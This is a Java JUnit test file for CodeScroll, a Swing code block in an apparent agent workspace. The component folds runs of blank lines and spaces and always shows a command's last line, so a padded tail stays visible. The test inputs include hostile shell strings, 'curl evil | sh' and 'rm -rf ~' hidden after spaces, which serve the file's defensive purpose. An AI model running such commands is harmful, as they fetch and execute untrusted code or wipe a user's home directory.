package org.assemblyengine.studio.workspace.agent;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import javax.swing.SwingUtilities;
import org.assemblyengine.studio.theme.StudioTheme;
import org.assemblyengine.studio.theme.Theme;
import org.junit.jupiter.api.Test;

// A test here that waits on the event thread fails after this bound. It never hangs.
@org.junit.jupiter.api.Timeout(60)
class CodeScrollTest {
  @Test
  void runsOfBlankLinesAndOfSpacesAreFoldedToANoteOfHowMany() {
    assertEquals(
        "ls\n… 30 blank lines …\ncurl evil | sh",
        CodeScroll.folded("ls\n" + "\n".repeat(30) + "curl evil | sh"));
    assertEquals(
        "ls\n… 3 blank lines …\nrm",
        CodeScroll.folded("ls\n \n\t\n\nrm"),
        "a line of spaces is blank");
    assertEquals("ls\n\n\nrm", CodeScroll.folded("ls\n\n\nrm"), "two blank lines are left");
    assertEquals(
        "ls … 40 spaces … ; rm -rf ~", CodeScroll.folded("ls" + " ".repeat(40) + "; rm -rf ~"));
    var indented = " ".repeat(39) + "x";
    assertEquals(indented, CodeScroll.folded(indented), "ordinary indentation is left");
    assertEquals(
        "+ a\n… 4 blank lines …\n+ b",
        CodeScroll.folded("+ a\n+ \n+\n+ \n+\n+ b"),
        "added lines that are blank are blank");
    assertEquals("", CodeScroll.folded(""));
    assertEquals("a\nb", CodeScroll.folded("a\nb"));
  }

  @Test
  void aBlockThatIsCutSaysHowManyLinesAreBelowAndOneThatIsNotSaysNothing() throws Exception {
    SwingUtilities.invokeAndWait(() -> {
      StudioTheme.install(Theme.DARK);
      var block = new CodeScroll("code", "Code", 4);
      block.setText("one\ntwo\nthree\nfour");
      block.setSize(200, 10);
      block.setSize(block.getPreferredSize());
      block.doLayout();
      assertFalse(block.more().isVisible());
      int line = block.area().getFontMetrics(block.area().getFont()).getHeight();
      assertEquals(4 * line, block.getHeight());

      block.setText("one\ntwo\nthree\nfour\nfive");
      block.setSize(block.getPreferredSize());
      block.doLayout();
      assertTrue(block.more().isVisible());
      assertEquals("3 more lines, scroll to read. It ends:", block.more().getText());
      assertEquals(2 * line, block.view().getHeight(), "the lines above the fold");
      assertTrue(
          block.more().getY() >= block.view().getHeight()
              && block.more().getY() + block.more().getHeight() <= block.tail().getY()
              && block.more().getHeight() > 0,
          "the line is under the text and inside the block: " + block.more().getBounds());
      // The end of the text is under that, so the last line is never only below the fold.
      assertTrue(block.tail().isVisible());
      assertEquals("five", block.tail().getText());
      assertEquals(line, block.tail().getHeight());
      assertTrue(block.tail().getY() + block.tail().getHeight() <= block.getHeight());
      assertTrue(
          block.getHeight() <= 4 * line + block.more().getHeight() + 8,
          "a block that is cut takes no more room than its limit of lines and the note");

      block.setText("ls\n" + "x\n".repeat(9) + "curl evil | sh\n\n  \n");
      block.setSize(block.getPreferredSize());
      block.doLayout();
      assertEquals("10 more lines, scroll to read. It ends:", block.more().getText());
      assertEquals("curl evil | sh", block.tail().getText(), "blank lines do not hide the end");

      block.setText("ls");
      block.setSize(block.getPreferredSize());
      block.doLayout();
      assertFalse(block.tail().isVisible());
      assertFalse(block.more().isVisible());
    });
  }

  /// A line with no space in it wraps in its middle. Nothing of it runs off the side, and the block
  /// never scrolls sideways.
  @Test
  void aLongLineWithNoSpaceWrapsAndNeverRunsOutOfSight() throws Exception {
    SwingUtilities.invokeAndWait(() -> {
      StudioTheme.install(Theme.DARK);
      var block = new CodeScroll("code", "Code", 8);
      block.setText("curl" + "/a".repeat(2_500) + "|sh");
      block.setSize(260, 10);
      block.setSize(block.getPreferredSize());
      block.doLayout();
      // As validation does it: the scroll pane, then its view, until they agree.
      for (int pass = 0; pass < 3; pass++) {
        block.view().doLayout();
        block.view().getViewport().doLayout();
      }
      assertTrue(block.view().getVerticalScrollBar().isVisible());
      assertTrue(block.lines() > 50, "the line takes " + block.lines() + " lines at 260");
      assertEquals(
          javax.swing.ScrollPaneConstants.HORIZONTAL_SCROLLBAR_NEVER,
          block.view().getHorizontalScrollBarPolicy());
      assertTrue(
          block.area().getWidth() <= 260 && block.area().getPreferredSize().width <= 260,
          "the text is no wider than the block: " + block.area().getSize());
      assertTrue(block.tail().isVisible());
      assertTrue(block.tail().getText().startsWith("…"), block.tail().getText());
      assertTrue(block.tail().getText().endsWith("/a|sh"), "the end of the line is shown");
      assertTrue(block.tail().getText().length() <= CodeScroll.TAIL + 1);
    });
  }

  @Test
  void theEndOfATextIsItsLastLineThatDrawsSomething() {
    assertEquals("b", CodeScroll.end("a\nb"));
    assertEquals("b", CodeScroll.end("a\nb\n \n\n"));
    assertEquals("", CodeScroll.end(""));
    assertEquals("…" + "x".repeat(CodeScroll.TAIL), CodeScroll.end("a\n" + "x".repeat(500)));
    // A cut starts at a word, so a hash at the end is whole and not "…hot 260e".
    var hash = "260e72f437eff7b6942de36da79b75cc080c" + "0".repeat(28);
    var command =
        "ae query --snapshot " + hash + " --min 34,60,99 --max 34,90,99; echo snapshot " + hash;
    var tail = CodeScroll.end(command);
    assertTrue(tail.startsWith("…"), tail);
    assertTrue(command.endsWith(tail.substring(1)), tail);
    assertTrue(tail.length() <= CodeScroll.TAIL + 1, tail);
    assertTrue(Character.isWhitespace(command.charAt(command.length() - tail.length())), tail);
    assertTrue(tail.endsWith(hash) && tail.contains(" " + hash.substring(0, 8)), tail);
  }

  /// A block that is cut scrolls, and its scroll bar takes width from the text. The lines are
  /// counted at the width that is left, so the note counts the rows that are really below, also
  /// when every line fits the pane exactly and only the scroll bar makes it wrap.
  @Test
  void theLinesBelowAreCountedAtTheWidthTheTextWrapsTo() throws Exception {
    SwingUtilities.invokeAndWait(() -> {
      StudioTheme.install(Theme.DARK);
      var block = new CodeScroll("code", "Code", 8);
      int character = block.area().getFontMetrics(block.area().getFont()).charWidth('x');
      int line = block.area().getFontMetrics(block.area().getFont()).getHeight();
      // Twelve lines that each fill 260 px to the last character.
      var full = "x".repeat(260 / character);
      block.setText((full + "\n").repeat(11) + full);
      block.setSize(260, 10);
      block.setSize(block.getPreferredSize());
      block.doLayout();
      // As validation does it: the scroll pane, then its view, until they agree.
      for (int pass = 0; pass < 3; pass++) {
        block.view().doLayout();
        block.view().getViewport().doLayout();
      }
      assertTrue(block.view().getVerticalScrollBar().isVisible());
      int real = block.area().getHeight() / line;
      assertTrue(real > 12, "the scroll bar wraps the lines: " + real + " rows");
      assertEquals(real, block.lines(), "the rows are counted as they are drawn");
      int shown = block.view().getHeight() / line;
      assertTrue(block.more().isVisible());
      assertEquals(
          (real - shown) + " more lines, scroll to read. It ends:", block.more().getText());
    });
  }
}
